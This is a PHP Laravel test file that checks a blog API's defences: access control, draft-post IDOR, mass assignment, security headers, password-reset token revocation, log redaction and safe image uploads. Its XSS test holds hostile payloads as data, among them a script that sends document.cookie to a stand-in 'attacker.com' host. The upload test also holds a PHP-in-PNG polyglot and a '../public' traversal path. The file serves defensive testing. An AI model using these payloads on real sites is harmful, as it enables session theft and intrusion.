<?php

declare(strict_types=1);

namespace Tests\Feature;

use App\Enums\PostStatus;
use App\Enums\PostType;
use App\Models\Category;
use App\Models\Post;
use App\Models\User;
use App\Notifications\PasswordResetLinkNotification;
use App\Services\InputSanitizer;
use App\Services\SecureFileUploadService;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Log;
use Illuminate\Support\Facades\Notification;
use Illuminate\Support\Facades\Storage;
use Laravel\Sanctum\Sanctum;
use Psr\Log\LoggerInterface;
use Tests\TestCase;

class SecurityAuditTest extends TestCase
{
    use RefreshDatabase;

    private Category $category;

    protected function setUp(): void
    {
        parent::setUp();

        $this->category = Category::create([
            'name' => 'Security & Networking',
            'slug' => 'cyber-security',
            'posts_count' => 0,
        ]);
    }

    public function test_unauthenticated_request_to_mutation_routes_is_rejected_with_401(): void
    {
        $this->postJson('/api/v1/posts', ['title' => 'Test'])->assertStatus(401);
        $this->putJson('/api/v1/posts/1', ['title' => 'Test'])->assertStatus(401);
        $this->deleteJson('/api/v1/posts/1')->assertStatus(401);
        $this->postJson('/api/v1/dev/cache/flush')->assertStatus(401);
        $this->postJson('/api/v1/uploads/image')->assertStatus(401);
    }

    public function test_non_admin_cannot_flush_cache_returns_403(): void
    {
        $regularUser = User::factory()->create(['is_admin' => false]);
        Sanctum::actingAs($regularUser);

        $response = $this->postJson('/api/v1/dev/cache/flush');
        $response->assertStatus(403);
    }

    public function test_user_cannot_update_or_delete_another_users_post_returns_403(): void
    {
        $userA = User::factory()->create(['name' => 'User A']);
        $userB = User::factory()->create(['name' => 'User B']);

        $post = Post::create([
            'author_id' => $userA->id,
            'category_id' => $this->category->id,
            'title' => 'First user post',
            'slug' => 'user-a-post',
            'excerpt' => 'Summary',
            'body' => 'Body content',
            'type' => PostType::ARTICLE,
            'status' => PostStatus::PUBLISHED,
            'published_at' => now(),
        ]);

        Sanctum::actingAs($userB);
        $this->putJson("/api/v1/posts/{$post->id}", ['title' => 'Malicious attacker title'])
            ->assertStatus(403);

        $this->deleteJson("/api/v1/posts/{$post->id}")
            ->assertStatus(403);
    }

    public function test_admin_can_update_and_delete_any_post(): void
    {
        $userA = User::factory()->create();
        $admin = User::factory()->create(['is_admin' => true]);

        $post = Post::create([
            'author_id' => $userA->id,
            'category_id' => $this->category->id,
            'title' => 'User post',
            'slug' => 'user-post-for-admin',
            'excerpt' => 'Summary',
            'body' => 'Body',
            'type' => PostType::ARTICLE,
            'status' => PostStatus::PUBLISHED,
            'published_at' => now(),
        ]);

        Sanctum::actingAs($admin);
        $this->putJson("/api/v1/posts/{$post->id}", ['title' => 'Edited by admin'])
            ->assertStatus(200);

        $this->deleteJson("/api/v1/posts/{$post->id}")
            ->assertStatus(200);
    }

    public function test_draft_and_archived_posts_cannot_be_read_by_guests_or_other_users_idor(): void
    {
        $owner = User::factory()->create();
        $otherUser = User::factory()->create();
        $admin = User::factory()->create(['is_admin' => true]);

        $draftPost = Post::create([
            'author_id' => $owner->id,
            'category_id' => $this->category->id,
            'title' => 'Owner confidential draft',
            'slug' => 'secret-user-draft',
            'excerpt' => 'Private content',
            'body' => 'Confidential draft body text',
            'type' => PostType::ARTICLE,
            'status' => PostStatus::DRAFT,
            'views_count' => 0,
        ]);

        // 1. Guest probing by ID or slug gets 404 and does not increment views
        $this->getJson("/api/v1/posts/{$draftPost->id}")->assertStatus(404);
        $this->getJson("/api/v1/posts/{$draftPost->slug}")->assertStatus(404);

        // 2. Guest filtering ?status=draft gets 403
        $this->getJson('/api/v1/posts?status=draft')->assertStatus(403);

        // 3. Other regular user probing draft gets 404 on show, and empty list on ?status=draft
        Sanctum::actingAs($otherUser);
        $this->getJson("/api/v1/posts/{$draftPost->id}")->assertStatus(404);
        $otherList = $this->getJson('/api/v1/posts?status=draft');
        $otherList->assertStatus(200);
        $this->assertCount(0, $otherList->json('data'));

        // Views must still be 0
        $draftPost->refresh();
        $this->assertEquals(0, $draftPost->views_count);

        // 4. Owner and Admin CAN view the draft
        Sanctum::actingAs($owner);
        $this->getJson("/api/v1/posts/{$draftPost->id}")->assertStatus(200);

        Sanctum::actingAs($admin);
        $this->getJson("/api/v1/posts/{$draftPost->slug}")->assertStatus(200);
    }

    public function test_non_admin_cannot_set_is_featured_or_spoof_author_id(): void
    {
        $userA = User::factory()->create(['is_admin' => false]);
        $userB = User::factory()->create(['is_admin' => false]);

        Sanctum::actingAs($userA);
        $createResponse = $this->postJson('/api/v1/posts', [
            'author_id' => $userB->id,
            'category_id' => $this->category->id,
            'title' => 'Attempt to self-promote featured listing',
            'excerpt' => 'Summary',
            'body' => 'Listing content body',
            'type' => 'listing',
            'is_featured' => true,
        ]);

        $createResponse->assertStatus(201);
        $created = Post::latest('id')->firstOrFail();

        $this->assertEquals($userA->id, $created->author_id);
        $this->assertFalse($created->is_featured);

        // Attempt to elevate is_featured via PUT
        $this->putJson("/api/v1/posts/{$created->id}", [
            'is_featured' => true,
        ])->assertStatus(200);

        $created->refresh();
        $this->assertFalse($created->is_featured);
    }

    public function test_xss_payloads_and_regex_bypass_vectors_in_post_fields_are_sanitized(): void
    {
        $user = User::factory()->create();
        Sanctum::actingAs($user);

        $xssTitle = 'Test <script>alert("XSS")</script> Title';
        $xssExcerpt = '<iframe src="javascript:alert(1)"></iframe>Article summary';
        $xssBody = '<p>Clean body text</p>'
            .'<script>fetch("http://attacker.com/steal?c="+document.cookie)</script>'
            .'<svg/onload=alert(1)>'
            .'<img src="x" onerror="alert(1)">'
            .'<a href=javascript:alert(1)>Click</a>'
            .'<a href="&#x6a;avascript:alert(2)">Obfuscated link</a>';

        $response = $this->postJson('/api/v1/posts', [
            'category_id' => $this->category->id,
            'title' => $xssTitle,
            'excerpt' => $xssExcerpt,
            'body' => $xssBody,
            'type' => 'article',
        ]);

        $response->assertStatus(201);
        $savedPost = Post::where('category_id', $this->category->id)->latest('id')->first();

        $this->assertNotNull($savedPost);
        $this->assertStringNotContainsString('<script>', $savedPost->title);
        $this->assertStringNotContainsString('alert("XSS")', $savedPost->title);
        $this->assertStringNotContainsString('<iframe>', $savedPost->excerpt);
        $this->assertStringNotContainsString('<script>', $savedPost->body);
        $this->assertStringNotContainsString('onerror=', $savedPost->body);
        $this->assertStringNotContainsString('onload=', $savedPost->body);
        $this->assertStringNotContainsString('<svg', $savedPost->body);
        $this->assertStringNotContainsString('javascript:', strtolower($savedPost->body));
        $this->assertStringContainsString('Clean body text', $savedPost->body);

        // Verify direct sanitizer behavior too
        $cleaned = InputSanitizer::cleanRichText('<svg/onload=alert(1)><b>safe</b>');
        $this->assertStringNotContainsString('onload', $cleaned);
        $this->assertStringContainsString('<b>safe</b>', $cleaned);
    }

    public function test_sql_wildcard_characters_in_search_are_handled_safely(): void
    {
        $response = $this->getJson('/api/v1/posts?q=%%__&use_cache=0');
        $response->assertStatus(200);
        $this->assertIsArray($response->json('data'));
    }

    public function test_security_headers_are_present_in_responses(): void
    {
        $response = $this->getJson('/api/v1/health');

        $response->assertStatus(200);
        $response->assertHeader('X-Content-Type-Options', 'nosniff');
        $response->assertHeader('X-Frame-Options', 'DENY');
        $response->assertHeader('X-XSS-Protection', '1; mode=block');
        $response->assertHeader('Referrer-Policy', 'strict-origin-when-cross-origin');
        $this->assertTrue($response->headers->has('Content-Security-Policy'));
    }

    public function test_auth_tokens_expire_and_password_reset_revokes_previous_sessions(): void
    {
        $registerResponse = $this->postJson('/api/v1/auth/register', [
            'name' => 'Security Test User',
            'email' => 'security.tester@example.com',
            'password' => 'StrongP@ssw0rd123',
            'bio' => 'Security QA Analyst',
        ]);

        $registerResponse->assertStatus(201)
            ->assertJsonStructure([
                'status',
                'data' => [
                    'user' => ['id', 'name', 'avatar'],
                    'access_token',
                    'token_type',
                    'expires_at',
                ],
            ]);

        $userInDb = User::where('email', 'security.tester@example.com')->firstOrFail();
        $this->assertNotEquals('StrongP@ssw0rd123', $userInDb->password);
        $this->assertTrue(Hash::check('StrongP@ssw0rd123', $userInDb->password));
        $this->assertNotNull($userInDb->tokens()->first()?->expires_at);

        // Failed login attempt
        $this->postJson('/api/v1/auth/login', [
            'email' => 'security.tester@example.com',
            'password' => 'WrongPassword!',
        ])->assertStatus(401);

        // Successful login
        $loginRes = $this->postJson('/api/v1/auth/login', [
            'email' => 'security.tester@example.com',
            'password' => 'StrongP@ssw0rd123',
        ]);
        $loginRes->assertStatus(200)
            ->assertJsonStructure(['data' => ['access_token', 'token_type', 'expires_at']]);

        // Verify password reset sends email notification and revokes all tokens on completion
        Notification::fake();
        $this->assertGreaterThanOrEqual(2, $userInDb->tokens()->count());

        $this->postJson('/api/v1/auth/forgot-password', [
            'email' => 'security.tester@example.com',
        ])->assertStatus(200);

        $capturedToken = '';
        Notification::assertSentTo(
            $userInDb,
            PasswordResetLinkNotification::class,
            function (PasswordResetLinkNotification $notification) use ($userInDb, &$capturedToken): bool {
                $mailMessage = $notification->toMail($userInDb);
                $this->assertStringContainsString('reset_token=', (string) $mailMessage->actionUrl);
                $capturedToken = $notification->token;

                return $capturedToken !== '';
            }
        );

        $this->postJson('/api/v1/auth/reset-password', [
            'email' => 'security.tester@example.com',
            'token' => $capturedToken,
            'password' => 'NewStrongP@ss999',
            'password_confirmation' => 'NewStrongP@ss999',
        ])->assertStatus(200);

        $userInDb->refresh();
        $this->assertTrue(Hash::check('NewStrongP@ss999', $userInDb->password));
        $this->assertEquals(0, $userInDb->tokens()->count());
    }

    public function test_passwords_are_redacted_from_sql_telemetry_log(): void
    {
        $user = User::factory()->create([
            'password' => Hash::make('SuperSecretPassword123!'),
        ]);

        Sanctum::actingAs($user);
        $response = $this->getJson('/api/v1/auth/me');
        $response->assertStatus(200);

        $sqlLog = $response->json('meta.telemetry.sql_log');
        foreach ($sqlLog as $log) {
            $this->assertStringNotContainsString('SuperSecretPassword123!', $log['sql']);
        }
    }

    public function test_security_audit_events_are_logged_on_failed_login_and_forbidden_actions(): void
    {
        $channelLogger = \Mockery::mock(LoggerInterface::class);
        $channelLogger->shouldReceive('warning')->twice();

        Log::shouldReceive('channel')
            ->with('security')
            ->twice()
            ->andReturn($channelLogger);

        $user = User::factory()->create(['is_admin' => false]);
        $this->postJson('/api/v1/auth/login', [
            'email' => $user->email,
            'password' => 'InvalidPass123',
        ])->assertStatus(401);

        Sanctum::actingAs($user);
        $this->postJson('/api/v1/dev/cache/flush')->assertStatus(403);
    }

    public function test_production_env_blocks_n_plus_1_simulation_and_redacts_sql_log_for_non_admins(): void
    {
        $originalEnv = app()['env'];
        app()['env'] = 'production';

        try {
            $response = $this->getJson('/api/v1/posts?use_cache=0&simulate_n_plus_1=1');
            $response->assertStatus(200);
            $this->assertTrue($response->json('meta.telemetry.eager_loading_active'));
            $this->assertSame([], $response->json('meta.telemetry.sql_log'));
        } finally {
            app()['env'] = $originalEnv;
        }
    }

    public function test_secure_file_upload_service_and_endpoint_reject_dangerous_files_and_reencode_images(): void
    {
        Storage::fake('public');
        $uploader = new SecureFileUploadService;

        // 1. Reject fake PHP file pretending to be image
        $fakePhpFile = UploadedFile::fake()->createWithContent('exploit.php.png', "<?php echo 'malicious'; ?>");
        try {
            $uploader->storeImage($fakePhpFile);
            $this->fail('Expected InvalidArgumentException for polyglot/fake image');
        } catch (\InvalidArgumentException $e) {
            $this->assertNotEmpty($e->getMessage());
        }

        // 2. Reject invalid directory traversal
        $validImage = UploadedFile::fake()->image('avatar.jpg', 200, 200)->size(500);
        try {
            $uploader->storeImage($validImage, '../public');
            $this->fail('Expected InvalidArgumentException for invalid directory');
        } catch (\InvalidArgumentException $e) {
            $this->assertNotEmpty($e->getMessage());
        }

        // 3. Endpoint test with authenticated user
        $user = User::factory()->create();
        Sanctum::actingAs($user);

        $uploadResponse = $this->postJson('/api/v1/uploads/image', [
            'image' => $validImage,
            'directory' => 'avatars',
        ]);

        $uploadResponse->assertStatus(201)
            ->assertJsonStructure(['status', 'data' => ['url']]);
    }
}
